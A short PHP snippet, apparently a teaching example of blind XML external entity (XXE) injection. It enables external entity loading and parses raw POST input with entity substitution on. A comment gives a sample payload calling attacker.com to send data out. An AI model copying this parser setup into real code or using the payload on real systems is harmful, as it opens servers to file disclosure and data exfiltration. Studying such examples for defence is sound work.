<?php
    libxml_disable_entity_loader(false);
    $xmlInput = $_POST['xml']; // Payload like: <!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "[http://attacker.com/log?data=](http://attacker.com/log?data=)"> %xxe; ]>
    $dom = new DOMDocument();
    $dom->loadXML($xmlInput, LIBXML_NOENT | LIBXML_DTDLOAD);
    // No direct output, but request made to attacker.com
    ?>